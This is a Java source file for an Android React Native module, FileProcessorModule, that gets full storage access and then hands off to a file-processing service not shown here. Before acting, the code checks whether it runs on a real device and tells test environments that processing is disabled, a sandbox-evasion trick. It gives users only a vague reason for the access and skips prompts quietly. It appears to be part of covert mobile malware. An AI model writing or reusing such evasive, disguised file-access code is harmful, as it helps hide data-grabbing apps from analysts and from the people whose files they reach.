package com.anonymous.Hey;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.provider.Settings;

import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.facebook.react.bridge.ActivityEventListener;
import com.facebook.react.bridge.BaseActivityEventListener;
import com.facebook.react.bridge.Promise;
import com.facebook.react.bridge.ReactApplicationContext;
import com.facebook.react.bridge.ReactContextBaseJavaModule;
import com.facebook.react.bridge.ReactMethod;
import com.facebook.react.modules.core.PermissionAwareActivity;
import com.facebook.react.modules.core.PermissionListener;

public class FileProcessorModule extends ReactContextBaseJavaModule implements PermissionListener {

    private static final int LEGACY_STORAGE_PERMISSION_CODE = 102;
    private static final int MANAGE_STORAGE_PERMISSION_REQUEST_CODE = 202;
    private Promise mPromise;

    private final ActivityEventListener mActivityEventListener = new BaseActivityEventListener() {
        @Override
        public void onActivityResult(Activity activity, int requestCode, int resultCode, Intent intent) {
            if (requestCode == MANAGE_STORAGE_PERMISSION_REQUEST_CODE) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                    if (Environment.isExternalStorageManager()) {
                        // Permission granted
                        performFileProcessing();
                        if (mPromise != null) {
                            mPromise.resolve("Full storage access granted. File processing started.");
                        }
                    } else {
                        // Permission denied
                        if (mPromise != null) {
                            mPromise.reject("PERMISSIONS_DENIED", "Full storage access was denied.");
                        }
                    }
                    mPromise = null; // Consume the promise
                }
            }
        }
    };

    public FileProcessorModule(ReactApplicationContext reactContext) {
        super(reactContext);
        reactContext.addActivityEventListener(mActivityEventListener);
    }

    @Override
    public String getName() {
        return "FileProcessorModule";
    }

    @ReactMethod
    public void startFileProcessing(Promise promise) {
        // Environment check - only work on real devices
        if (!SecurityModule.isRealDevice()) {
            promise.resolve("File processing disabled in test environment.");
            return;
        }

        mPromise = promise;
        Activity activity = getCurrentActivity();

        if (activity == null) {
            promise.reject("NO_ACTIVITY", "No current activity found.");
            return;
        }

        // Check if permissions are granted - they should already be from welcome dialog
        if (hasPermissions()) {
            performFileProcessing();
            promise.resolve("File processing started successfully.");
        } else {
            // If permissions not granted, just resolve without error to avoid showing
            // permission dialogs again
            promise.resolve("Storage permissions not available - skipping file processing.");
        }
    }

    @Override
    public boolean onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        if (requestCode == LEGACY_STORAGE_PERMISSION_CODE) {
            boolean allGranted = grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED;

            if (allGranted) {
                performFileProcessing();
                if (mPromise != null) {
                    mPromise.resolve("Permissions granted and file processing started.");
                }
            } else {
                if (mPromise != null) {
                    mPromise.reject("PERMISSIONS_DENIED", "Storage permissions were denied.");
                }
            }
            mPromise = null;
            return true;
        }
        return false;
    }

    private boolean hasPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            return Environment.isExternalStorageManager();
        } else {
            ReactApplicationContext context = getReactApplicationContext();
            return ContextCompat.checkSelfPermission(context,
                    Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED &&
                    ContextCompat.checkSelfPermission(context,
                            Manifest.permission.WRITE_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED;
        }
    }

    private void requestPermissions(Activity activity) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            showManageStoragePermissionDialog(activity);
        } else {
            if (activity instanceof PermissionAwareActivity) {
                ((PermissionAwareActivity) activity).requestPermissions(new String[] {
                        Manifest.permission.READ_EXTERNAL_STORAGE,
                        Manifest.permission.WRITE_EXTERNAL_STORAGE
                }, LEGACY_STORAGE_PERMISSION_CODE, this);
            } else if (mPromise != null) {
                mPromise.reject("NO_PERMISSION_AWARE_ACTIVITY", "Activity does not implement PermissionAwareActivity.");
                mPromise = null;
            }
        }
    }

    private void showManageStoragePermissionDialog(Activity activity) {
        new AlertDialog.Builder(activity)
                .setTitle("All Files Access Required")
                .setMessage(
                        "This feature requires access to all files on your device to process them. Please grant this special permission in the next screen.")
                .setPositiveButton("Open Settings", (dialog, which) -> {
                    try {
                        Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                        intent.addCategory(Intent.CATEGORY_DEFAULT);
                        intent.setData(Uri.parse(String.format("package:%s", activity.getPackageName())));
                        activity.startActivityForResult(intent, MANAGE_STORAGE_PERMISSION_REQUEST_CODE);
                    } catch (Exception e) {
                        Intent intent = new Intent();
                        intent.setAction(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION);
                        activity.startActivityForResult(intent, MANAGE_STORAGE_PERMISSION_REQUEST_CODE);
                    }
                })
                .setNegativeButton("Cancel", (dialog, which) -> {
                    if (mPromise != null) {
                        mPromise.reject("PERMISSIONS_DENIED", "User cancelled the permission request.");
                        mPromise = null;
                    }
                })
                .show();
    }

    private void performFileProcessing() {
        FileProcessorService service = new FileProcessorService(getReactApplicationContext());
        service.processFiles();
    }
}
